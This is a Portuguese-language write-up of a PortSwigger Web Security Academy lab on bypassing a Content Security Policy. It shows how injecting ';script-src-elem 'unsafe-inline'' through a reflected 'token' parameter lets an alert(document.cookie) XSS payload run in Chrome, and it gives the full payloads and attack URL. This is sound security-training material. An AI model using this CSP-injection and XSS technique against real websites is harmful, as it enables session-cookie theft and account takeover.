# Lab 30 — Reflected XSS protected by CSP, with CSP bypass

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass  
**Categoria:** XSS

## Objetivo
Executar `alert(document.cookie)` bypassando a CSP via injeção de política.

## Vulnerabilidade
A aplicação tem XSS refletido mas é protegida por CSP. A CSP é construída dinamicamente usando o parâmetro `token` da requisição, que é refletido na diretiva `report-uri`. Ao injetar um ponto-e-vírgula seguido da diretiva `script-src-elem 'unsafe-inline'`, é possível adicionar essa diretiva à política. No Chrome, `script-src-elem` sobrescreve o `script-src` existente, habilitando scripts inline.

```
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-RANDOM'; report-uri /csp-report?token=TOKEN
```

## Passos para resolver
1. Acesse o lab e observe os parâmetros `search` e `token` na URL
2. Inspecione o header `Content-Security-Policy` na resposta via Burp
3. Identifique que `token` é refletido no `report-uri`
4. Injete `;script-src-elem 'unsafe-inline'` no parâmetro `token`
5. Injete `<script>alert(document.cookie)</script>` no parâmetro `search`
6. Acesse a URL completa com ambos os parâmetros

## Payload
**Parâmetro `token` (injeção na CSP):**
```
;script-src-elem 'unsafe-inline'
```

**Parâmetro `search` (payload XSS):**
```html
<script>alert(document.cookie)</script>
```

**URL completa:**
```
https://[LAB-ID].web-security-academy.net/?search=<script>alert(document.cookie)</script>&token=;script-src-elem 'unsafe-inline'
```

## Por que funciona
O parâmetro `token` é inserido diretamente na diretiva `report-uri` da CSP sem sanitização. Ao injetar `;script-src-elem 'unsafe-inline'`, a CSP resultante fica:
```
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-RANDOM'; report-uri /csp-report?token=;script-src-elem 'unsafe-inline'
```
No Chrome, a diretiva `script-src-elem` controla especificamente elementos `<script>` e, quando presente, sobrescreve o `script-src` existente. Com `'unsafe-inline'` habilitado via `script-src-elem`, o `<script>alert(document.cookie)</script>` do parâmetro `search` é executado normalmente. Funciona apenas no Chrome (suporte ao `script-src-elem`).
